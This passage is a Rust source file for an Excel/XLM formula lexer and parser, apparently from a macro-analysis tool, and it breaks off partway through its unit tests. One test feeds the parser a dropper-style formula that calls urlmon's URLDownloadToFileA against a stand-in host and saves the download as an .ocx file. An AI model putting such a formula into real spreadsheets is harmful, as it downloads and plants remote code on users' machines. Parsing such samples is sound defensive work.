use std::mem::discriminant;

use docu_core::excel::{
    CellRef, column_to_index, format_cell_ref, index_to_column, parse_cell_addr,
};

use crate::error::{Result, XlmError};

const MAX_EXPR_DEPTH: usize = 64;
const BASE_PARSER_STEP_BUDGET: usize = 4096;
const PARSER_STEPS_PER_TOKEN: usize = 96;

// Excel formula parser used for XLM macro cells and generated formulas. Binary
// BIFF formulas are parsed by the internal workbook formula-token renderer from
// [MS-XLS] Ptg records; this text parser covers the user-visible formula
// language (`A1`, `R1C1`, arrays, operators, strings, and function calls).
#[derive(Clone, Debug, PartialEq, serde::Serialize)]
pub enum Coord {
    Absolute(i32),
    Relative(i32),
    Current,
}

#[derive(Clone, Debug, PartialEq, serde::Serialize)]
pub enum ParsedCellRef {
    A1(CellRef),
    R1C1 {
        sheet: Option<String>,
        row: Coord,
        col: Coord,
    },
}

impl ParsedCellRef {
    pub fn resolve(&self, current: &CellRef) -> Option<CellRef> {
        match self {
            Self::A1(cell_ref) => {
                let mut resolved = cell_ref.clone();
                if resolved.sheet.is_none() {
                    resolved.sheet = current.sheet.clone();
                }
                Some(resolved)
            }
            Self::R1C1 { sheet, row, col } => {
                let row = resolve_coord(row, current.row as i32)?;
                let current_col = column_to_index(&current.col)? as i32;
                let col = resolve_coord(col, current_col)?;
                Some(CellRef::new(
                    sheet.clone().or_else(|| current.sheet.clone()),
                    index_to_column(col as u32)?,
                    row as u32,
                ))
            }
        }
    }
}

fn resolve_coord(coord: &Coord, current: i32) -> Option<i32> {
    let value = match coord {
        Coord::Absolute(value) => *value,
        Coord::Relative(offset) => current + *offset,
        Coord::Current => current,
    };
    (value > 0).then_some(value)
}

fn canonical_cell_text(cell: &ParsedCellRef, original: &str) -> String {
    match cell {
        ParsedCellRef::A1(cell_ref) => format_cell_ref(cell_ref),
        ParsedCellRef::R1C1 { .. } => original.to_string(),
    }
}

fn canonical_raw_argument_text(text: &str) -> String {
    // Excel formula syntax allows `$` absolute-reference markers outside
    // strings. Canonical text drops them while preserving quoted text exactly.
    let mut canonical = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    let mut in_string = false;

    while let Some(ch) = chars.next() {
        if ch == '"' {
            canonical.push(ch);
            if in_string && matches!(chars.peek(), Some('"')) {
                canonical.push(chars.next().expect("peeked"));
            } else {
                in_string = !in_string;
            }
            continue;
        }

        if !in_string
            && ch == '$'
            && chars
                .peek()
                .is_some_and(|next| next.is_ascii_alphanumeric())
        {
            continue;
        }

        canonical.push(ch);
    }

    canonical
}

#[derive(Clone, Debug, PartialEq, serde::Serialize)]
pub enum ExprKind {
    Empty,
    Number(f64),
    Text(String),
    Bool(bool),
    Error(String),
    Name(String),
    DefinedName {
        sheet: Option<String>,
        name: String,
    },
    Cell(ParsedCellRef),
    Range {
        start: ParsedCellRef,
        end: ParsedCellRef,
        selected: Option<ParsedCellRef>,
    },
    Array(Vec<Expr>),
    Group(Box<Expr>),
    Unary {
        op: String,
        expr: Box<Expr>,
    },
    Binary {
        op: String,
        left: Box<Expr>,
        right: Box<Expr>,
    },
    FunctionCall {
        name: Box<Expr>,
        args: Vec<Expr>,
    },
}

#[derive(Clone, Debug, PartialEq, serde::Serialize)]
pub struct Expr {
    pub kind: ExprKind,
    pub text: String,
}

impl Expr {
    fn new(kind: ExprKind, text: String) -> Self {
        Self { kind, text }
    }
}

#[derive(Clone, Debug, PartialEq)]
enum TokenKind {
    Eq,
    LParen,
    RParen,
    LBrace,
    RBrace,
    Comma,
    Semicolon,
    Colon,
    Bang,
    Dollar,
    LBracket,
    RBracket,
    Plus,
    Minus,
    Star,
    Slash,
    Percent,
    Caret,
    Amp,
    Comp(String),
    Number(String),
    String(String),
    SingleQuoted(String),
    Raw(String),
    Ident(String),
    Bool(bool),
    Error(String),
    Eof,
}

#[derive(Clone, Debug)]
struct Token {
    kind: TokenKind,
    start: usize,
    end: usize,
}

pub fn parse_formula(input: &str) -> Result<Expr> {
    let tokens = lex(input)?;
    let step_budget = BASE_PARSER_STEP_BUDGET + tokens.len() * PARSER_STEPS_PER_TOKEN;
    parse_formula_tokens(input, tokens, step_budget)
}

fn parse_formula_tokens(input: &str, tokens: Vec<Token>, step_budget: usize) -> Result<Expr> {
    let mut parser = Parser {
        input,
        tokens,
        pos: 0,
        expr_depth: 0,
        step_budget,
    };
    if parser.at_kind(&TokenKind::Eq) {
        parser.bump();
    }
    let expr = parser.parse_expr(0)?;
    parser.expect_eof()?;
    Ok(expr)
}

fn lex(input: &str) -> Result<Vec<Token>> {
    let mut tokens = Vec::new();
    let mut iter = input.char_indices().peekable();

    while let Some((start, ch)) = iter.next() {
        if ch.is_whitespace() {
            continue;
        }

        let token = match ch {
            '=' => {
                if matches!(iter.peek(), Some((_, '='))) {
                    let (end, _) = iter.next().expect("peeked");
                    Token {
                        kind: TokenKind::Comp("==".to_string()),
                        start,
                        end: end + 1,
                    }
                } else {
                    Token {
                        kind: TokenKind::Eq,
                        start,
                        end: start + 1,
                    }
                }
            }
            '(' => simple(TokenKind::LParen, start),
            ')' => simple(TokenKind::RParen, start),
            '{' => simple(TokenKind::LBrace, start),
            '}' => simple(TokenKind::RBrace, start),
            ',' => simple(TokenKind::Comma, start),
            ';' => simple(TokenKind::Semicolon, start),
            ':' => simple(TokenKind::Colon, start),
            '!' => simple(TokenKind::Bang, start),
            '$' => simple(TokenKind::Dollar, start),
            '[' => simple(TokenKind::LBracket, start),
            ']' => simple(TokenKind::RBracket, start),
            '+' => simple(TokenKind::Plus, start),
            '-' => simple(TokenKind::Minus, start),
            '*' => simple(TokenKind::Star, start),
            '/' => simple(TokenKind::Slash, start),
            '%' => simple(TokenKind::Percent, start),
            '^' => simple(TokenKind::Caret, start),
            '&' => simple(TokenKind::Amp, start),
            '>' | '<' => {
                let mut end = start + 1;
                let mut op = ch.to_string();
                if let Some((next_idx, next_ch)) = iter.peek().copied() {
                    if next_ch == '=' || (ch == '<' && next_ch == '>') {
                        iter.next();
                        end = next_idx + 1;
                        op.push(next_ch);
                    }
                }
                Token {
                    kind: TokenKind::Comp(op),
                    start,
                    end,
                }
            }
            '"' => {
                let mut value = String::new();
                let mut end = start + 1;
                while let Some((idx, next_ch)) = iter.next() {
                    end = idx + next_ch.len_utf8();
                    if next_ch == '"' {
                        if matches!(iter.peek(), Some((_, '"'))) {
                            iter.next();
                            end += 1;
                            value.push('"');
                        } else {
                            break;
                        }
                    } else {
                        value.push(next_ch);
                    }
                }
                Token {
                    kind: TokenKind::String(value),
                    start,
                    end,
                }
            }
            '\'' => {
                let mut value = String::new();
                let mut end = start + 1;
                for (idx, next_ch) in iter.by_ref() {
                    end = idx + next_ch.len_utf8();
                    if next_ch == '\'' {
                        break;
                    }
                    value.push(next_ch);
                }
                Token {
                    kind: TokenKind::SingleQuoted(value),
                    start,
                    end,
                }
            }
            ch if is_raw_start(ch) => {
                let mut value = ch.to_string();
                let mut end = start + ch.len_utf8();
                while let Some((idx, next_ch)) = iter.peek().copied() {
                    if is_raw_delimiter(next_ch) {
                        break;
                    }
                    iter.next();
                    end = idx + next_ch.len_utf8();
                    value.push(next_ch);
                }
                Token {
                    kind: TokenKind::Raw(value),
                    start,
                    end,
                }
            }
            '#' => {
                let (value, end) = if let Some(error) = excel_error_literal_at(&input[start..]) {
                    for _ in error[1..].chars() {
                        iter.next();
                    }
                    (error.to_string(), start + error.len())
                } else {
                    let mut value = String::from('#');
                    let mut end = start + 1;
                    while let Some((idx, next_ch)) = iter.peek().copied() {
                        if next_ch.is_whitespace()
                            || matches!(
                                next_ch,
                                ',' | ';' | ')' | '(' | '+' | '-' | '*' | '/' | '&'
                            )
                        {
                            break;
                        }
                        iter.next();
                        end = idx + next_ch.len_utf8();
                        value.push(next_ch);
                    }
                    (value, end)
                };
                Token {
                    kind: TokenKind::Error(value),
                    start,
                    end,
                }
            }
            ch if ch.is_ascii_digit()
                || ch == '.' && iter.peek().is_some_and(|(_, c)| c.is_ascii_digit()) =>
            {
                let mut value = ch.to_string();
                let mut end = start + ch.len_utf8();
                let mut seen_dot = ch == '.';
                while let Some((idx, next_ch)) = iter.peek().copied() {
                    if next_ch.is_ascii_digit() {
                        iter.next();
                        end = idx + next_ch.len_utf8();
                        value.push(next_ch);
                    } else if next_ch == '.' && !seen_dot {
                        iter.next();
                        end = idx + 1;
                        seen_dot = true;
                        value.push('.');
                    } else {
                        break;
                    }
                }
                Token {
                    kind: TokenKind::Number(value),
                    start,
                    end,
                }
            }
            ch if is_ident_start(ch) => {
                let mut value = ch.to_string();
                let mut end = start + ch.len_utf8();
                while let Some((idx, next_ch)) = iter.peek().copied() {
                    if is_ident_continue(next_ch) {
                        iter.next();
                        end = idx + next_ch.len_utf8();
                        value.push(next_ch);
                    } else {
                        break;
                    }
                }
                match value.to_ascii_lowercase().as_str() {
                    "true" => Token {
                        kind: TokenKind::Bool(true),
                        start,
                        end,
                    },
                    "false" => Token {
                        kind: TokenKind::Bool(false),
                        start,
                        end,
                    },
                    _ => Token {
                        kind: TokenKind::Ident(value),
                        start,
                        end,
                    },
                }
            }
            other => {
                return Err(XlmError::Parse(format!(
                    "unexpected character {other:?} at byte {start}"
                )));
            }
        };
        tokens.push(token);
    }

    tokens.push(Token {
        kind: TokenKind::Eof,
        start: input.len(),
        end: input.len(),
    });
    Ok(tokens)
}

fn simple(kind: TokenKind, start: usize) -> Token {
    Token {
        kind,
        start,
        end: start + 1,
    }
}

fn excel_error_literal_at(input: &str) -> Option<&'static str> {
    [
        "#DIV/0!", "#VALUE!", "#NAME?", "#NULL!", "#NUM!", "#REF!", "#N/A",
    ]
    .into_iter()
    .find(|error| input.starts_with(error))
}

fn is_ident_start(ch: char) -> bool {
    ch.is_alphabetic() || matches!(ch, '_' | '\\' | '?' | '.')
}

fn is_ident_continue(ch: char) -> bool {
    ch.is_alphanumeric() || matches!(ch, '_' | '\\' | '?' | '.')
}

fn is_raw_start(ch: char) -> bool {
    ch.is_control() && !ch.is_whitespace()
}

fn is_raw_delimiter(ch: char) -> bool {
    ch.is_whitespace()
        || matches!(
            ch,
            ',' | ';'
                | ')'
                | '('
                | '{'
                | '}'
                | '+'
                | '-'
                | '*'
                | '/'
                | '%'
                | '&'
                | '='
                | '<'
                | '>'
                | ':'
        )
}

struct Parser<'a> {
    input: &'a str,
    tokens: Vec<Token>,
    pos: usize,
    expr_depth: usize,
    step_budget: usize,
}

impl Parser<'_> {
    fn parse_expr(&mut self, min_prec: u8) -> Result<Expr> {
        self.consume_step("expression")?;
        self.with_expr_depth("expression", |parser| parser.parse_expr_inner(min_prec))
    }

    fn parse_expr_inner(&mut self, min_prec: u8) -> Result<Expr> {
        let mut left = self.parse_unary()?;
        while let Some((op, prec)) = self.current_binary_op() {
            if prec < min_prec {
                break;
            }
            self.bump();
            let right = self.parse_expr(prec + 1)?;
            let text = format!("{}{}{}", left.text, op, right.text);
            left = Expr::new(
                ExprKind::Binary {
                    op,
                    left: Box::new(left),
                    right: Box::new(right),
                },
                text,
            );
        }
        Ok(left)
    }

    fn parse_unary(&mut self) -> Result<Expr> {
        self.consume_step("unary expression")?;
        self.with_expr_depth("unary expression", |parser| parser.parse_unary_inner())
    }

    fn parse_unary_inner(&mut self) -> Result<Expr> {
        if matches!(self.current().kind, TokenKind::Plus | TokenKind::Minus) {
            let op = match &self.current().kind {
                TokenKind::Plus => "+",
                TokenKind::Minus => "-",
                _ => unreachable!(),
            }
            .to_string();
            self.bump();
            let expr = self.parse_unary()?;
            let text = format!("{}{}", op, expr.text);
            Ok(Expr::new(
                ExprKind::Unary {
                    op,
                    expr: Box::new(expr),
                },
                text,
            ))
        } else {
            self.parse_postfix()
        }
    }

    fn parse_postfix(&mut self) -> Result<Expr> {
        self.consume_step("postfix expression")?;
        let mut expr = self.parse_primary()?;
        let mut wrap_depth = 1usize;
        loop {
            self.consume_step("postfix expression")?;
            if self.at_kind(&TokenKind::Colon) {
                let start_text = expr.text.clone();
                let start = match expr.kind {
                    ExprKind::Cell(cell) => cell,
                    _ => {
                        return Err(XlmError::Parse(format!(
                            "range start must be a cell near {}",
                            expr.text
                        )));
                    }
                };
                self.bump();
                let end_expr = self.parse_primary()?;
                let end_text = end_expr.text.clone();
                let end = match end_expr.kind {
                    ExprKind::Cell(cell) => cell,
                    _ => {
                        return Err(XlmError::Parse(format!(
                            "range end must be a cell near {}",
                            end_expr.text
                        )));
                    }
                };
                let mut selected = None;
                let mut text = format!("{start_text}:{end_text}");
                if self.at_kind(&TokenKind::Colon) {
                    self.bump();
                    let selected_expr = self.parse_primary()?;
                    text.push(':');
                    text.push_str(&selected_expr.text);
                    selected = match selected_expr.kind {
                        ExprKind::Cell(cell) => Some(cell),
                        _ => None,
                    };
                }
                expr = Expr::new(
                    ExprKind::Range {
                        start,
                        end,
                        selected,
                    },
                    text,
                );
            } else if self.at_kind(&TokenKind::LParen) {
                let args = self.parse_arglist()?;
                let arg_text = args
                    .iter()
                    .map(|arg| arg.text.clone())
                    .collect::<Vec<_>>()
                    .join(",");
                let text = format!("{}({})", expr.text, arg_text);
                expr = Expr::new(
                    ExprKind::FunctionCall {
                        name: Box::new(expr),
                        args,
                    },
                    text,
                );
            } else if self.at_kind(&TokenKind::Percent) {
                self.bump();
                let text = format!("{}%", expr.text);
                expr = Expr::new(
                    ExprKind::Unary {
                        op: "%".to_string(),
                        expr: Box::new(expr),
                    },
                    text,
                );
            } else {
                break;
            }
            wrap_depth += 1;
            self.ensure_expr_depth(wrap_depth, "postfix expression")?;
        }
        Ok(expr)
    }

    fn parse_arglist(&mut self) -> Result<Vec<Expr>> {
        self.consume_step("argument list")?;
        self.expect_kind(TokenKind::LParen)?;
        let mut args = Vec::new();
        if self.at_kind(&TokenKind::RParen) {
            self.bump();
            return Ok(args);
        }
        loop {
            self.consume_step("argument list")?;
            if matches!(
                self.current().kind,
                TokenKind::Comma | TokenKind::Semicolon | TokenKind::RParen
            ) {
                args.push(Expr::new(ExprKind::Empty, String::new()));
            } else {
                args.push(self.parse_arg_expr()?);
            }

            if matches!(self.current().kind, TokenKind::Comma | TokenKind::Semicolon) {
                self.bump();
                continue;
            }

            self.expect_kind(TokenKind::RParen)?;
            break;
        }
        Ok(args)
    }

    fn parse_arg_expr(&mut self) -> Result<Expr> {
        self.consume_step("argument expression")?;
        let checkpoint = self.pos;
        match self.parse_expr(0) {
            Ok(expr) if self.at_arg_end() => Ok(expr),
            Ok(_) | Err(_) => {
                self.pos = checkpoint;
                self.parse_raw_argument()
            }
        }
    }

    fn at_arg_end(&self) -> bool {
        matches!(
            self.current().kind,
            TokenKind::Comma | TokenKind::Semicolon | TokenKind::RParen | TokenKind::Eof
        )
    }

    fn parse_raw_argument(&mut self) -> Result<Expr> {
        self.consume_step("raw argument recovery")?;
        let start = self.current().start;
        let mut end = start;
        let mut depth = 0usize;

        loop {
            self.consume_step("raw argument recovery")?;
            match self.current().kind {
                TokenKind::Eof => break,
                TokenKind::Comma | TokenKind::Semicolon if depth == 0 => break,
                TokenKind::RParen if depth == 0 => break,
                TokenKind::LParen | TokenKind::LBrace | TokenKind::LBracket => depth += 1,
                TokenKind::RParen | TokenKind::RBrace | TokenKind::RBracket => {
                    depth = depth.saturating_sub(1)
                }
                _ => {}
            }
            end = self.current().end;
            self.bump();
        }

        let text = canonical_raw_argument_text(&self.slice(start, end));
        Ok(Expr::new(ExprKind::Name(text.clone()), text))
    }

    fn parse_primary(&mut self) -> Result<Expr> {
        self.consume_step("primary expression")?;
        match self.current().kind.clone() {
            TokenKind::Number(_) if self.next_is_bang() => self.parse_reference_or_name(),
            TokenKind::Number(value) => {
                let token = self.bump().clone();
                let parsed = value
                    .parse::<f64>()
                    .map_err(|_| XlmError::Parse(format!("invalid number {value}")))?;
                Ok(Expr::new(
                    ExprKind::Number(parsed),
                    self.slice(token.start, token.end),
                ))
            }
            TokenKind::String(value) => {
                let token = self.bump().clone();
                Ok(Expr::new(
                    ExprKind::Text(value),
                    self.slice(token.start, token.end),
                ))
            }
            TokenKind::Bool(value) => {
                let token = self.bump().clone();
                Ok(Expr::new(
                    ExprKind::Bool(value),
                    self.slice(token.start, token.end),
                ))
            }
            TokenKind::Error(value) => {
                let token = self.bump().clone();
                Ok(Expr::new(
                    ExprKind::Error(value),
                    self.slice(token.start, token.end),
                ))
            }
            TokenKind::LParen => {
                let start = self.current().start;
                self.bump();
                let expr = self.parse_expr(0)?;
                self.expect_kind(TokenKind::RParen)?;
                let end = self.previous().end;
                Ok(Expr::new(
                    ExprKind::Group(Box::new(expr)),
                    self.slice(start, end),
                ))
            }
            TokenKind::LBrace => self.parse_array(),
            TokenKind::Ident(_)
            | TokenKind::SingleQuoted(_)
            | TokenKind::Raw(_)
            | TokenKind::Bang
            | TokenKind::Dollar => self.parse_reference_or_name(),
            TokenKind::Eof => Err(XlmError::Parse("unexpected end of formula".to_string())),
            other => Err(XlmError::Parse(format!(
                "unexpected token {other:?} at byte {}",
                self.current().start
            ))),
        }
    }

    fn next_is_bang(&self) -> bool {
        self.tokens
            .get(self.pos + 1)
            .is_some_and(|token| matches!(token.kind, TokenKind::Bang))
    }

    fn parse_array(&mut self) -> Result<Expr> {
        self.consume_step("array expression")?;
        self.with_expr_depth("array expression", |parser| parser.parse_array_inner())
    }

    fn parse_array_inner(&mut self) -> Result<Expr> {
        let start = self.current().start;
        self.expect_kind(TokenKind::LBrace)?;
        let mut values = Vec::new();
        if self.at_kind(&TokenKind::RBrace) {
            self.bump();
            return Ok(Expr::new(
                ExprKind::Array(values),
                self.slice(start, self.previous().end),
            ));
        }
        loop {
            self.consume_step("array expression")?;
            values.push(self.parse_expr(0)?);
            if matches!(self.current().kind, TokenKind::Comma | TokenKind::Semicolon) {
                self.bump();
                continue;
            }
            self.expect_kind(TokenKind::RBrace)?;
            break;
        }
        Ok(Expr::new(
            ExprKind::Array(values),
            self.slice(start, self.previous().end),
        ))
    }

    fn with_expr_depth<T>(
        &mut self,
        context: &'static str,
        parse: impl FnOnce(&mut Self) -> Result<T>,
    ) -> Result<T> {
        self.expr_depth += 1;
        let result = if self.expr_depth > MAX_EXPR_DEPTH {
            Err(XlmError::Parse(format!(
                "{context} nesting is too deep near byte {}",
                self.current().start
            )))
        } else {
            parse(self)
        };
        self.expr_depth -= 1;
        result
    }

    fn ensure_expr_depth(&self, depth: usize, context: &'static str) -> Result<()> {
        if depth > MAX_EXPR_DEPTH {
            Err(XlmError::Parse(format!(
                "{context} nesting is too deep near byte {}",
                self.current().start
            )))
        } else {
            Ok(())
        }
    }

    fn consume_step(&mut self, context: &'static str) -> Result<()> {
        self.step_budget = self.step_budget.checked_sub(1).ok_or_else(|| {
            XlmError::Parse(format!(
                "{context} parser work budget exhausted near byte {}",
                self.current().start
            ))
        })?;
        Ok(())
    }

    fn parse_reference_or_name(&mut self) -> Result<Expr> {
        self.consume_step("reference or name")?;
        let start = self.current().start;
        let mut sheet = None;

        if self.at_kind(&TokenKind::Bang) {
            self.bump();
        } else if let Some(sheet_name) = self.current_sheet_prefix() {
            sheet = Some(sheet_name);
            self.bump();
            self.expect_kind(TokenKind::Bang)?;
        }

        if let Some(cell) = self.try_parse_cell(sheet.clone())? {
            let end = self.previous().end;
            let original = self.slice(start, end);
            let text = canonical_cell_text(&cell, &original);
            return Ok(Expr::new(ExprKind::Cell(cell), text));
        }

        match self.current().kind.clone() {
            TokenKind::Ident(name) => {
                let token = self.bump().clone();
                let text = self.slice(start, token.end);
                if sheet.is_some() {
                    Ok(Expr::new(ExprKind::DefinedName { sheet, name }, text))
                } else {
                    Ok(Expr::new(ExprKind::Name(name), text))
                }
            }
            TokenKind::Raw(name) => {
                let token = self.bump().clone();
                let text = self.slice(start, token.end);
                Ok(Expr::new(ExprKind::Name(name), text))
            }
            TokenKind::SingleQuoted(name) => {
                let token = self.bump().clone();
                let text = self.slice(start, token.end);
                Ok(Expr::new(ExprKind::Name(name), text))
            }
            _ => Err(XlmError::Parse(format!(
                "expected name or cell at byte {}",
                self.current().start
            ))),
        }
    }

    fn current_sheet_prefix(&self) -> Option<String> {
        let next = self.tokens.get(self.pos + 1)?;
        if !matches!(next.kind, TokenKind::Bang) {
            return None;
        }
        match &self.current().kind {
            TokenKind::Ident(value) => Some(value.clone()),
            TokenKind::Number(value) => Some(value.clone()),
            TokenKind::SingleQuoted(value) => Some(value.clone()),
            _ => None,
        }
    }

    fn try_parse_cell(&mut self, sheet: Option<String>) -> Result<Option<ParsedCellRef>> {
        self.consume_step("cell reference")?;
        let checkpoint = self.pos;

        if let Some(cell) = self.try_parse_a1_cell(sheet.clone())? {
            return Ok(Some(cell));
        }
        self.pos = checkpoint;

        if let Some(cell) = self.try_parse_r1c1_cell(sheet)? {
            return Ok(Some(cell));
        }
        self.pos = checkpoint;
        Ok(None)
    }

    fn try_parse_a1_cell(&mut self, sheet: Option<String>) -> Result<Option<ParsedCellRef>> {
        let checkpoint = self.pos;
        let mut raw = String::new();

        if self.at_kind(&TokenKind::Dollar) {
            raw.push('$');
            self.bump();
        }

        match self.current().kind.clone() {
            TokenKind::Ident(value) => {
                raw.push_str(&value);
                self.bump();
            }
            _ => {
                self.pos = checkpoint;
                return Ok(None);
            }
        }

        if self.at_kind(&TokenKind::Dollar) {
            raw.push('$');
            self.bump();
        }

        if let TokenKind::Number(value) = self.current().kind.clone() {
            raw.push_str(&value);
            self.bump();
        }

        if let Some(cell) = parse_cell_addr(&raw) {
            let mut cell = cell;
            cell.sheet = sheet.or(cell.sheet);
            return Ok(Some(ParsedCellRef::A1(cell)));
        }

        self.pos = checkpoint;
        Ok(None)
    }

    fn try_parse_r1c1_cell(&mut self, sheet: Option<String>) -> Result<Option<ParsedCellRef>> {
        let checkpoint = self.pos;
        let row = match self.current().kind.clone() {
            TokenKind::Ident(value) if value.eq_ignore_ascii_case("r") => {
                self.bump();
                self.parse_r1c1_coord()?
            }
            TokenKind::Ident(value) => {
                if let Some((row, col)) = parse_compact_r1c1(&value) {
                    self.bump();
                    return Ok(Some(ParsedCellRef::R1C1 { sheet, row, col }));
                }
                self.pos = checkpoint;
                return Ok(None);
            }
            _ => {
                self.pos = checkpoint;
                return Ok(None);
            }
        };

        match self.current().kind.clone() {
            TokenKind::Ident(value) if value.eq_ignore_ascii_case("c") => {
                self.bump();
                let col = self.parse_r1c1_coord()?;
                Ok(Some(ParsedCellRef::R1C1 { sheet, row, col }))
            }
            _ => {
                self.pos = checkpoint;
                Ok(None)
            }
        }
    }

    fn parse_r1c1_coord(&mut self) -> Result<Coord> {
        if self.at_kind(&TokenKind::LBracket) {
            self.bump();
            let sign = if self.at_kind(&TokenKind::Minus) {
                self.bump();
                -1
            } else if self.at_kind(&TokenKind::Plus) {
                self.bump();
                1
            } else {
                1
            };
            let number = match self.current().kind.clone() {
                TokenKind::Number(value) => {
                    self.bump();
                    value.parse::<i32>().map_err(|_| {
                        XlmError::Parse(format!("invalid R1C1 relative value {value}"))
                    })?
                }
                _ => 0,
            };
            self.expect_kind(TokenKind::RBracket)?;
            return Ok(Coord::Relative(sign * number));
        }

        if let TokenKind::Number(value) = self.current().kind.clone() {
            self.bump();
            return value
                .parse::<i32>()
                .map(Coord::Absolute)
                .map_err(|_| XlmError::Parse(format!("invalid R1C1 absolute value {value}")));
        }

        Ok(Coord::Current)
    }

    fn current_binary_op(&self) -> Option<(String, u8)> {
        match &self.current().kind {
            TokenKind::Comp(op) => Some((normalize_comp(op), 1)),
            TokenKind::Eq => Some(("=".to_string(), 1)),
            TokenKind::Amp => Some(("&".to_string(), 2)),
            TokenKind::Plus => Some(("+".to_string(), 3)),
            TokenKind::Minus => Some(("-".to_string(), 3)),
            TokenKind::Star => Some(("*".to_string(), 4)),
            TokenKind::Slash => Some(("/".to_string(), 4)),
            TokenKind::Caret => Some(("^".to_string(), 5)),
            _ => None,
        }
    }

    fn at_kind(&self, kind: &TokenKind) -> bool {
        discriminant(&self.current().kind) == discriminant(kind)
    }

    fn expect_kind(&mut self, kind: TokenKind) -> Result<()> {
        if self.at_kind(&kind) {
            self.bump();
            Ok(())
        } else {
            Err(XlmError::Parse(format!(
                "expected {kind:?}, found {:?} at byte {}",
                self.current().kind,
                self.current().start
            )))
        }
    }

    fn expect_eof(&self) -> Result<()> {
        if matches!(self.current().kind, TokenKind::Eof) {
            Ok(())
        } else {
            Err(XlmError::Parse(format!(
                "trailing input at byte {}",
                self.current().start
            )))
        }
    }

    fn current(&self) -> &Token {
        &self.tokens[self.pos]
    }

    fn previous(&self) -> &Token {
        &self.tokens[self.pos.saturating_sub(1)]
    }

    fn bump(&mut self) -> &Token {
        let pos = self.pos;
        if !matches!(self.tokens[pos].kind, TokenKind::Eof) {
            self.pos += 1;
        }
        &self.tokens[pos]
    }

    fn slice(&self, start: usize, end: usize) -> String {
        self.input[start..end].to_string()
    }
}

fn normalize_comp(op: &str) -> String {
    if op == "==" {
        "=".to_string()
    } else {
        op.to_string()
    }
}

fn parse_compact_r1c1(value: &str) -> Option<(Coord, Coord)> {
    let lower = value.to_ascii_lowercase();
    let rest = lower.strip_prefix('r')?;
    let c_index = rest.find('c')?;
    let (row_part, col_part_with_c) = rest.split_at(c_index);
    let col_part = &col_part_with_c[1..];
    let row = if row_part.is_empty() {
        Coord::Current
    } else {
        Coord::Absolute(row_part.parse().ok()?)
    };
    let col = if col_part.is_empty() {
        Coord::Current
    } else {
        Coord::Absolute(col_part.parse().ok()?)
    };
    Some((row, col))
}

#[cfg(test)]
mod tests {
    use super::{ExprKind, ParsedCellRef, lex, parse_formula, parse_formula_tokens};

    #[test]
    fn parses_binary_and_call() {
        let expr = parse_formula("=CONCATENATE(\"A\",CHAR(66))").unwrap();
        assert!(matches!(expr.kind, ExprKind::FunctionCall { .. }));
    }

    #[test]
    fn parses_r1c1_relative() {
        let expr = parse_formula("=R[1]C[-2]").unwrap();
        assert!(matches!(
            expr.kind,
            ExprKind::Cell(ParsedCellRef::R1C1 { .. })
        ));
    }

    #[test]
    fn parses_absolute_a1_reference() {
        let expr = parse_formula("=$BK$125").unwrap();
        assert!(matches!(expr.kind, ExprKind::Cell(ParsedCellRef::A1(_))));
        assert_eq!(expr.text, "BK125");
    }

    #[test]
    fn parses_numeric_sheet_a1_reference() {
        let expr = parse_formula("=2!A30").unwrap();
        assert!(matches!(expr.kind, ExprKind::Cell(ParsedCellRef::A1(_))));
        assert_eq!(expr.text, "2!A30");
    }

    #[test]
    fn parses_excel_error_literals_without_truncating_slashes() {
        let expr = parse_formula("=#N/A").unwrap();
        assert!(matches!(expr.kind, ExprKind::Error(ref error) if error == "#N/A"));
        assert_eq!(expr.text, "#N/A");

        let expr = parse_formula("=#DIV/0!/2").unwrap();
        assert!(matches!(expr.kind, ExprKind::Binary { ref op, .. } if op == "/"));
        assert_eq!(expr.text, "#DIV/0!/2");
    }

    #[test]
    fn canonicalizes_absolute_a1_text_in_formulas() {
        let expr = parse_formula(r#"=FORMULA("x",$BB$54)"#).unwrap();
        assert_eq!(expr.text, r#"FORMULA("x",BB54)"#);

        let expr = parse_formula(r#"=FOR.CELL("CurrentCell",$BTRR$167:$BTRR$11914,TRUE)"#).unwrap();
        assert_eq!(
            expr.text,
            r#"FOR.CELL("CurrentCell",BTRR167:BTRR11914,TRUE)"#
        );

        let expr = parse_formula("='Macro 1'!$B$12").unwrap();
        assert_eq!(expr.text, "'Macro 1'!B12");

        let expr = parse_formula(r#"=CALL("$B$1",$BTRR$167)"#).unwrap();
        assert_eq!(expr.text, r#"CALL("$B$1",BTRR167)"#);
    }

    #[test]
    fn recovers_raw_function_arguments() {
        let expr = parse_formula(
            r#"=CALL("urlmon","URLDownloadToFileA","JJCCBB",0,http://example.test/a/",..\iix.ocx",0,0)"#,
        )
        .unwrap();
        assert!(matches!(expr.kind, ExprKind::FunctionCall { .. }));
    }

    #[test]
    fn parses_control_bytes_as_raw_arguments() {
        let expr = parse_formula("=IF(SET.NAME(\"x\",1),User(\0\0\x01),)").unwrap();
        assert!(matches!(expr.kind, ExprKind::FunctionCall { .. }));
    }

    #[test]
    fn parses_digit_suffixed_function_names() {
        let expr = parse_formula("=ATAN2(A1,B1)").unwrap();
        assert!(matches!(expr.kind, ExprKind::FunctionCall { .. }));
    }

    #[test]
    fn parses_exponent_operator_in_grouped_arithmetic() {
        let expr = parse_formula("=((D11-$D$3)^2+(E11-$E$3)^2)").unwrap();
        assert_eq!(expr.text, "((D11-$D$3)^2+(E11-$E$3)^2)");
    }

    #[test]
    fn parses_postfix_percent_operator() {
        let expr = parse_formula("=IF(AE122=0,0,100%)").unwrap();
        assert_eq!(expr.text, "IF(AE122=0,0,100%)");

        let expr =
            parse_formula(r#"=SET.NAME("x",(GIATRIXAYLAP*TYLEBQLXL%)+(GIATRITHIETBI*TYLEBQLTB%))"#)
                .unwrap();
        assert_eq!(
            expr.text,
            r#"SET.NAME("x",(GIATRIXAYLAP*TYLEBQLXL%)+(GIATRITHIETBI*TYLEBQLTB%))"#
        );
    }

    #[test]
    fn parses_unicode_defined_names() {
        let expr = parse_formula("=WHILE(šœƒ<>\"EXCEL\")").unwrap();
        assert_eq!(expr.text, "WHILE(šœƒ<>\"EXCEL\")");
        assert!(matches!(expr.kind, ExprKind::FunctionCall { .. }));
    }

    #[test]
    fn parses_escaped_double_quote_inside_string_literal() {
        let expr = parse_formula(r##"=MID(" !""#$%&'()*+,-./01",9,1)"##).unwrap();
        let ExprKind::FunctionCall { args, .. } = expr.kind else {
            panic!("expected function call");
        };
        let ExprKind::Text(value) = &args[0].kind else {
            panic!("expected first argument to be a string literal");
        };

        assert_eq!(value, " !\"#$%&'()*+,-./01");
    }

    #[test]
    fn trailing_empty_function_argument_is_counted_once() {
